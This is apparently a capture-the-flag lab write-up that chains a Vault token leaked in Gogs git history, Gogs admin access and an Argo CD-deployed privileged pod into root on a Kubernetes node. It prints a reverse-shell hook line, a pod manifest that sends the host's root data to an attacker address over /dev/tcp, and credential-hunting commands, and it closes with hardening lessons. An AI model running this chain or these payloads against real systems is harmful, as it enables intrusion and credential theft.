# Lab United Kingdom — Git-Leaked Vault Token Chains Through Argo CD to a Privileged Pod and Node Root

**Safety & sharing note:** This is an offensive lab with a single `root` flag. No live credentials are printed. The Vault token, the Gogs admin password, and the final flag value are never needed to understand the path and are not reproduced here. Treat any lab token or access link as a secret and revoke or rotate it after the session.

## Lab objective

One target, `london` (176.16.208.43), reachable through the Ops Box. The box is a GitOps-driven single-node Kubernetes host exposing a DevOps toolchain (Gogs, Argo CD, Vault). The goal is the `root` flag at `/root/proof.txt` on the node. SSH is public-key only, so the path runs entirely through the web services and ends with a container escape via GitOps.

This is the "chain of small misconfigurations" family: every tool is safe on its own; chaining a secret left in Git history, an over-privileged Vault token, a Gogs admin account, and an unguarded Argo CD application walks you from anonymous to root on the node.

## Background — the moving parts

| Piece | What it does |
|-------|--------------|
| **Gogs** (8080) | Self-hosted Git. Public repos are browsable at `/explore/repos`; git **history** keeps "deleted" secrets. |
| **Vault** (8200) | HashiCorp secrets manager. A token's `policies` decide its reach; `root` policy = read everything. |
| `secret/gogs` (KV) | Vault key holding the **Gogs admin** credential. |
| **Gogs git hooks** | Admins can set a server-side `post-receive` hook — code execution on push. |
| `gogsadmin/infra` (repo) | Private repo containing `pod.yaml`; **Argo CD** deploys it to Kubernetes. |
| **Argo CD** (443) | GitOps controller. Syncs the `infra` repo to the cluster — it applies whatever manifest is in Git. |
| Kubernetes node | A `privileged` pod with `hostPath: /` is a full escape to the node's filesystem as root. |

## The vulnerability, in plain language

There is no single exploit — the box is a chain of configuration failures:

1. A Vault **root-policy token** was committed to a Gogs repo's `GUIDE.md` and later "removed" — but it survives in git history.
2. That token reads `secret/gogs`, which hands over the **Gogs admin** credential.
3. Gogs admin unlocks a private repo, `infra`, and the ability to set a **git hook** (RCE on the Gogs pod).
4. **Argo CD auto-syncs** `infra/pod.yaml` with no Pod Security Admission, so pushing a `privileged` pod that mounts the host filesystem gets it scheduled — and `chroot /host` yields root on the node.

```
Gogs public repo (git history)
      | leaked Vault token (root policy)
      v
Vault  secret/gogs  --> Gogs admin credential
      |
      v
Gogs admin --> private repo gogsadmin/infra  (watched by Argo CD)
      | overwrite pod.yaml with a privileged, hostPath:/ pod
      v
Argo CD sync --> privileged pod --> chroot /host --> uid=0 on the node --> /root/proof.txt
```

## Recon — finding the services

```
nmap -sV -sC -p- --min-rate 2000 176.16.208.43
```

| Port | Service | Notes |
|------|---------|-------|
| 22   | OpenSSH 8.9p1 | public-key only — passwords refused, so no spraying |
| 443  | nginx → Argo CD | GitOps continuous delivery |
| 8080 | nginx → Gogs | self-hosted Git |
| 8200 | nginx → Vault | UI at `/ui/`, API under `/v1/` |

Environment hostname: `octopoda.local`.

## Step 1 — Secret in Gogs history

```
# list public repos, clone them all, then grep the FULL history
curl -s http://176.16.208.43:8080/explore/repos | grep -o '/[a-z]*/[a-z0-9-]*"'
for r in john/frontend john/medusa jane/cubbyhole nick/vault-poc nick/sqr-079 nick/devops; do
  git clone -q http://176.16.208.43:8080/$r.git $(echo $r | tr / _); done
for d in */; do git -C "$d" log -p --all 2>/dev/null \
  | grep -oiE 'hv[sb]\.[A-Za-z0-9]+|s\.[A-Za-z0-9]{24,}'; done | sort -u
```

A Vault token (root policy) appears in the history of `jane/cubbyhole`, inside a deleted `GUIDE.md`. Value **redacted**. Deleting a secret in a later commit does not remove it from the repo.

## Step 2 — Vault root token → Gogs admin credential

```
export VAULT_ADDR=http://176.16.208.43:8200
export VAULT_TOKEN=<redacted>
curl -s -H "X-Vault-Token: $VAULT_TOKEN" $VAULT_ADDR/v1/auth/token/lookup-self   # policies: ["root"]
curl -s -H "X-Vault-Token: $VAULT_TOKEN" --request LIST $VAULT_ADDR/v1/secret     # -> ["gogs"]
curl -s -H "X-Vault-Token: $VAULT_TOKEN" $VAULT_ADDR/v1/secret/gogs               # -> gogsadmin:<redacted>
```

## Step 3 — Gogs admin → private GitOps repo + git-hook RCE

Authenticated as `gogsadmin`, two private repos appear: `gogsadmin/infra` and `gogsadmin/automation`. `infra/README.md` confirms Argo CD deploys `infra/pod.yaml`.

Set a `post-receive` hook on a repo we can push to (CSRF token taken from the hook settings page), then push to fire it:

```
POST /gogsadmin/infra/settings/hooks/git/post-receive   (_csrf=..., content=<hook>)
# hook body:  bash -i >& /dev/tcp/<attacker>/<port> 0>&1
git push          # triggers the hook
```

The shell lands as `uid=1000(git)` **inside the Gogs pod** — not the node. Its service account has no RBAC (every `SelfSubjectAccessReview` is `allowed:false`), so it can't create pods or read secrets directly. It only confirms that Argo CD is the way onto the node.

## Step 4 — Argo CD GitOps → privileged pod → node root

Overwrite `infra/pod.yaml` with a privileged pod. Two details make or break the sync:

- **Rename the pod** — a Pod is largely immutable, so editing the existing `nginx` pod makes Argo CD's apply fail on immutable fields and nothing deploys. A new name is created cleanly.
- **Reuse a cached image** (`nginx:1.14.2`) and `chroot /host` to use the node's own `bash` — the lab network has no internet, so pulling a fresh image (busybox) fails.

```yaml
apiVersion: v1
kind: Pod
metadata:
  name: debug-shell
spec:
  hostPID: true
  hostNetwork: true
  containers:
  - name: shell
    image: nginx:1.14.2            # already cached on the node
    securityContext: { privileged: true }
    command: ["/bin/sh","-c"]
    args:
      - |
        chroot /host /bin/bash -c '
          OUT=$( (id; ls -la /root; cat /root/proof.txt 2>/dev/null) )
          while true; do echo "$OUT" > /dev/tcp/<attacker-ip>/<port>; sleep 10; done'
    volumeMounts: [{ name: host, mountPath: /host }]
  volumes: [{ name: host, hostPath: { path: / } }]
```

```
cp pod.yaml ~/infra/pod.yaml && cd ~/infra
git commit -am "new pod" && git push        # Argo CD syncs within its reconcile interval
nc -lvnp <port>                              # catch the callback
```

On the next reconcile the pod runs as `uid=0(root)` on the node, reads `/root/proof.txt`, and sends it back. Flag **excluded** per the note above.

## Live verification

```
# in the callback listener:
=== id ===  -> uid=0(root) gid=0(root) groups=0(root)
=== ls /root ===  -> .kube/  kubelet.conf.bak  proof.txt
=== cat ===  -> flag_********_****_****_****_************   (redacted)
```

## Security lessons

- **Never commit secrets — history is forever.** Removing a token in a later commit leaves it fully readable in `git log -p --all`. Scan with gitleaks/trufflehog and **rotate** anything exposed.
- **Scope Vault tokens.** No `root`-policy tokens for app use; short TTLs. Storing a downstream admin credential (Gogs) behind a broadly-readable token turns one leak into the whole box.
- **Lock down Gogs.** Disable custom git hooks (`DISABLE_GIT_HOOKS=true`) and minimise admin accounts — admin here means arbitrary server-side code execution.
- **Guard GitOps.** Enforce Pod Security Admission (`restricted`) on Argo CD destination namespaces to reject `privileged`, `hostPath`, `hostPID`, `hostNetwork`; require signed commits / PR review on the deploy repo; give workload service accounts least-privilege RBAC.

## Interview summary

`london` chains four DevOps misconfigurations into node root. A Vault **root-policy token** was committed to a Gogs repo and only "deleted" in a later commit, so it survives in history; it reads `secret/gogs` and yields the **Gogs admin** credential. Admin exposes a private repo, `infra`, that **Argo CD** continuously deploys — and the ability to set a `post-receive` **git hook** for RCE inside the Gogs pod (whose service account has no RBAC, a dead end on its own). The real escalation is GitOps: overwrite `infra/pod.yaml` with a **privileged pod** mounting `hostPath: /`, give it a new name (Pods are immutable) and a **cached** image (no internet to pull one), and `chroot /host` to run as root on the node and read `/root/proof.txt`. Core lesson: a secret in Git plus a GitOps pipeline with no Pod Security Admission turns "anonymous" into "root on the cluster node."

**Flag captured — 200/200 points.**
